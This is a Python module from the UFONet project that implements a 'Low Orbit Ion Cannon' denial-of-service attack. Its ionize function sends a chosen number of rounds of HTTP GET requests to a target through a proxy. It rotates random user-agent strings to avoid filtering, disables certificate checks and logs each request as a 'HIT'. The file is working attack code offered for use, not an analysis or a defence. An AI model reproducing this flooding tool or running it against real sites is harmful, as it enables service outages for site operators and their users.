#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import sys, random
try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    from core._ensure import ensure
    if ensure('requests') is None or ensure('urllib3') is None:
        print("\nError importing: requests lib. \n\n To install it on Debian based systems:\n\n $ 'sudo apt-get install python3-requests'\n")
        sys.exit(2)
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# UFONet DoS Web LOIC (Low Orbit Ion Cannon)
def ionize(self, target, rounds, proxy, timeout):
    n=0
    try:
        proxyD = { 
              "http"  : proxy, 
            }
        for i in range(0, int(rounds)):
            n=n+1
            self.user_agent = random.choice(self.agents).strip()
            headers = {'User-Agent': str(self.user_agent)}
            try:
                r = requests.get(target, headers=headers, proxies=proxyD, verify=False, timeout=timeout)
                print("[Info] [AI] [LOIC] Firing 'pulse' ["+str(n)+"] -> [HIT!]")
            except Exception:
                print("[Error] [AI] LOIC: Failed to engage with 'pulse' ["+str(n)+"]")
    except Exception:
        print("[Error] [AI] [LOIC] Failing to engage... -> Is still target online? -> [Checking!]")

class LOIC(object):
    def __init__(self):
        self.agents_file = 'core/txt/user-agents.txt' # set source path to retrieve user-agents
        self.agents = []
        try:
            with open(self.agents_file) as f:
                for agent in f.readlines():
                    self.agents.append(agent)
        except Exception:
            pass
        if not self.agents:
            self.agents = ['Mozilla/5.0 (UFONet-LOIC)']

    def attacking(self, target, rounds, proxy, timeout=5):
        print("[Info] [AI] Low Orbit Ion Cannon (LOIC) is ready to fire: [" , rounds, "pulses ]")
        ionize(self, target, rounds, proxy, timeout) # attack with LOIC using threading
